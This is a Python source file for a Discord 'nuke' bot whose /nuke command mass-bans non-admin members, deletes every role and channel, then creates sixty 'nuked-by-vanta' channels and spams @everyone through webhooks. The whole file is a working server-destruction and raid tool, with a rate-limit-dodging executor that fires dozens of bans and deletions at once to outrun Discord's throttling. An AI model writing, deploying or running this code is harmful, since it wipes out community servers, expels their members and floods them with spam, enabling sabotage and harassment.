import os
import asyncio
import discord
from discord import app_commands
from discord.ext import commands

# --- THE TURBO SYSTEM ---
class TurboExecutor:
    def __init__(self):
        self.global_lock = asyncio.Lock()
        self.wait_until = 0.0

    async def run(self, coro_func):
        async with self.global_lock:
            now = asyncio.get_event_loop().time()
            if self.wait_until > now:
                await asyncio.sleep(self.wait_until - now)

        try:
            return await coro_func()
        except discord.HTTPException as e:
            if e.status == 429:
                retry_after = getattr(e, 'retry_after', 1.0)
                async with self.global_lock:
                    self.wait_until = asyncio.get_event_loop().time() + retry_after
                # DO NOT sleep here, let the other tasks loop and hit the lock
                return await coro_func()
            raise e

EXEC = TurboExecutor()

class NukeModal(discord.ui.Modal, title="Confirm Nuke"):
    confirm = discord.ui.TextInput(label="Type YES", placeholder="YES", required=True, max_length=3)
    ban = discord.ui.TextInput(label="Ban members? (yes/no)", placeholder="yes", required=True, max_length=3)

    def __init__(self, bot):
        super().__init__()
        self.bot = bot

    async def on_submit(self, interaction: discord.Interaction):
        if self.confirm.value.upper() != "YES":
            return await interaction.response.send_message("❌ Cancelled.", ephemeral=True)
        
        await interaction.response.defer()
        ban_enabled = self.ban.value.lower() == "yes"
        await self.bot.run_nuke(interaction, ban_enabled)

class NukeStartView(discord.ui.View):
    def __init__(self, bot, author):
        super().__init__(timeout=60)
        self.bot = bot
        self.author = author

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        return interaction.user.id == self.author.id

    @discord.ui.button(label="Open Confirmation", style=discord.ButtonStyle.danger)
    async def open_form(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(NukeModal(self.bot))

class NukeBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.all()
        super().__init__(command_prefix="!", intents=intents)

    async def setup_hook(self):
        await self.tree.sync()

    async def on_ready(self):
        print(f"LOGGED IN AS {self.user}")

    async def run_nuke(self, interaction: discord.Interaction, ban_enabled: bool):
        guild = interaction.guild
        author_id = interaction.user.id
        bot_id = self.user.id
        owner_id = guild.owner_id

        counts = {"banned": 0, "channels": 0, "roles": 0, "created": 0}

        # 1. TURBO BAN
        if ban_enabled:
            targets = [m for m in list(guild.members) if m.id not in (bot_id, author_id, owner_id) and not m.bot and not m.guild_permissions.administrator]
            
            # Fire 50 bans at once
            sem = asyncio.Semaphore(50) 
            async def do_ban(m: discord.Member):
                async with sem:
                    try:
                        await EXEC.run(lambda: m.ban(reason="Nuked."))
                        counts["banned"] += 1
                    except:
                        pass
            await asyncio.gather(*(do_ban(m) for m in targets))

        # 2. TURBO ROLES
        roles = [r for r in guild.roles if not r.is_default() and not r.managed and r < guild.me.top_role]
        # Fire 20 deletes at once
        role_sem = asyncio.Semaphore(20)
        async def kill_role(r: discord.Role):
            async with role_sem:
                try:
                    await EXEC.run(lambda: r.delete(reason="Nuked."))
                    counts["roles"] += 1
                except:
                    pass
        await asyncio.gather(*(kill_role(r) for r in roles))

        # 3. TURBO CHANNELS
        channels = list(guild.channels)
        # Fire 20 deletes at once
        del_sem = asyncio.Semaphore(20)
        async def kill_channel(ch: discord.abc.GuildChannel):
            async with del_sem:
                try:
                    await EXEC.run(lambda: ch.delete(reason="Nuked."))
                    counts["channels"] += 1
                except:
                    pass
        await asyncio.gather(*(kill_channel(c) for c in channels))

        # 4. TURBO SPAM
        spam_text = "@everyone **NUKED**"
        
        async def create_and_spam(_i: int):
            try:
                # Create channel
                channel = await EXEC.run(lambda: guild.create_text_channel(name="nuked-by-vanta"))
                
                # Create webhook
                webhook = await EXEC.run(lambda: channel.create_webhook(name="Vanta"))
                
                # Spam via webhook
                for _ in range(3):
                    await webhook.send(spam_text, allowed_mentions=discord.AllowedMentions(everyone=True))
                
                counts["created"] += 1
            except:
                pass

        # Fire 60 channels at once
        await asyncio.gather(*(create_and_spam(i) for i in range(60)))

        # 5. SEND REPORT
        embed = discord.Embed(
            title="☢️ COMPLETE",
            description=f"**Banned:** {counts['banned']}\n**Deleted:** {counts['channels']} ch · {counts['roles']} roles\n**Created:** {counts['created']} ch",
            color=discord.Color.red()
        )
        try:
            await interaction.channel.send(embed=embed)
        except:
            pass

bot = NukeBot()

@bot.tree.command(name="nuke", description="Nuke this server")
@app_commands.checks.has_permissions(administrator=True)
async def nuke_cmd(interaction: discord.Interaction):
    embed = discord.Embed(title="☢️ Nuke this server", description="Click to confirm.", color=discord.Color.red())
    view = NukeStartView(bot, interaction.user)
    await interaction.response.send_message(embed=embed, view=view, ephemeral=True)

if __name__ == "__main__":
    bot.run(os.environ["DISCORD_TOKEN"])
